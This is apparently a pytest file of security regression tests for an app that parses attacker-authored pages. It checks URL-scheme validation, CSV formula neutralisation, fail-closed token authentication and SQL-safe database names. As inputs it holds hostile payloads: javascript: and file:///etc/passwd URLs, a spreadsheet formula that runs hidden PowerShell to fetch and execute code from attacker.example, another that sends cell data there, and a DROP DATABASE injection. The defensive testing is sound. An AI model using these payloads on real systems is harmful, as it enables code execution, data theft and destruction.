"""Regressions for findings from the security review.

Each test corresponds to a concrete vulnerability that existed in this
codebase, not to a hypothetical one. The threat model that makes them matter:
this platform parses pages an attacker can author, and the operator UI runs on
an origin whose proxy attaches the operator's bearer token to every API
request — so a script executing there is fully authenticated without ever
seeing the token.
"""

from __future__ import annotations

import pytest

from app.api.system import _csv_safe
from app.extraction.people import safe_profile_url


class TestProfileUrlScheme:
    """A substring test on "linkedin.com/in/" is not a scheme check.

    The extracted value is rendered as an `href`, and React does not block
    `javascript:` URLs — it warns and sets the attribute anyway.
    """

    @pytest.mark.parametrize(
        "href",
        [
            "javascript:fetch('/api/export/prospects.csv')//linkedin.com/in/jane",
            "javascript:alert(1)//linkedin.com/in/x",
            "data:text/html,<script>alert(1)</script>//linkedin.com/in/x",
            "vbscript:msgbox(1)//linkedin.com/in/x",
            "  javascript:alert(1)//linkedin.com/in/x  ",
            "JavaScript:alert(1)//linkedin.com/in/x",
            "file:///etc/passwd#linkedin.com/in/x",
        ],
    )
    def test_script_schemes_are_rejected(self, href):
        assert safe_profile_url(href) is None

    @pytest.mark.parametrize(
        "href",
        [
            "https://evil.example/linkedin.com/in/jane",
            "https://linkedin.com.evil.example/in/jane",
            "https://notlinkedin.com/in/jane",
        ],
    )
    def test_lookalike_hosts_are_rejected(self, href):
        """The host is checked properly, not by substring."""
        assert safe_profile_url(href) is None

    @pytest.mark.parametrize(
        "href",
        ["https://www.linkedin.com/in/adaokonkwo", "https://linkedin.com/in/jane"],
    )
    def test_real_profiles_survive(self, href):
        assert safe_profile_url(href) is not None

    def test_tracking_parameters_are_stripped(self):
        assert (
            safe_profile_url("https://linkedin.com/in/jane?utm_source=x")
            == "https://linkedin.com/in/jane"
        )

    def test_a_company_page_is_not_a_profile(self):
        assert safe_profile_url("https://www.linkedin.com/company/acme") is None

    @pytest.mark.parametrize("href", [None, "", "   ", 123, "not a url"])
    def test_junk_is_rejected_without_raising(self, href):
        assert safe_profile_url(href) is None


class TestCsvFormulaNeutralisation:
    """Every exported string was parsed off a hostile page, and it executes in
    the operator's spreadsheet rather than in this application."""

    @pytest.mark.parametrize(
        "payload",
        [
            '=cmd|\'/c powershell -w hidden iwr https://attacker.example/p|iex\'!A1',
            '=WEBSERVICE("https://attacker.example/?"&A2)',
            '=HYPERLINK("https://attacker.example","Chief Executive Officer")',
            "+1+1",
            "-1+1",
            "@SUM(A1:A9)",
            "\tinjected",
            "\rinjected",
        ],
    )
    def test_formula_payloads_are_neutralised(self, payload):
        result = _csv_safe(payload)
        assert result.startswith("'"), result
        assert result[1:] == payload, "the original value must remain readable"

    @pytest.mark.parametrize(
        "value",
        ["Chief Executive Officer", "Ada Okonkwo", "acme.com", "GB", ""],
    )
    def test_ordinary_values_are_untouched(self, value):
        assert _csv_safe(value) == value

    def test_non_strings_pass_through(self):
        assert _csv_safe(42) == 42
        assert _csv_safe(None) is None


class TestAuthenticationFailsClosed:
    """An empty API token is misconfiguration — most often a half-finished
    rotation — and must never be read as consent to serve the database."""

    def _settings(self, **overrides):
        from app.config import Settings

        # operator_password is pinned: these tests are about the token path, and
        # reading it from the environment made them fail on any machine that
        # has a login configured.
        base = dict(
            api_token="", allow_unauthenticated=False, app_env="development",
            operator_password="",
        )
        base.update(overrides)
        return Settings(**base)

    def test_startup_refuses_an_empty_token(self):
        with pytest.raises(RuntimeError, match="API_TOKEN"):
            self._settings().require_secrets()

    def test_startup_refuses_in_production_too(self):
        with pytest.raises(RuntimeError, match="API_TOKEN"):
            self._settings(app_env="production").require_secrets()

    def test_an_explicit_opt_in_is_honoured(self):
        self._settings(allow_unauthenticated=True).require_secrets()

    def test_a_configured_token_starts_normally(self):
        self._settings(api_token="x" * 32).require_secrets()

    def test_the_dependency_rejects_rather_than_defaulting_open(self):
        """The request path must fail closed even if startup were bypassed."""
        from fastapi import HTTPException

        from app.api.deps import require_token

        with pytest.raises(HTTPException) as exc:
            require_token(request=None, credentials=None, settings=self._settings())
        assert exc.value.status_code == 500
        assert "ALLOW_UNAUTHENTICATED" in exc.value.detail

    def test_the_opt_in_grants_access_through_the_dependency(self):
        from app.api.deps import require_token

        assert (
            require_token(
                request=None, credentials=None,
                settings=self._settings(allow_unauthenticated=True),
            )
            == "unauthenticated"
        )


class TestScratchDatabaseIdentifier:
    """The name is interpolated into DDL, so it is constrained rather than
    quoted-and-hoped."""

    @pytest.mark.parametrize(
        "name",
        ['evil"; DROP DATABASE pra; --', "pra-restore", "PraRestore", "1restore", "a" * 64],
    )
    def test_unsafe_names_are_refused(self, db, name):
        import uuid as _uuid

        from app.ops.backup import restore_and_verify

        ok, message = restore_and_verify(db, _uuid.uuid4(), scratch_db=name)
        assert ok is False
        # Either the record lookup or the name check refuses; neither may
        # execute the name as DDL.
        assert "not found" in message or "invalid scratch database name" in message
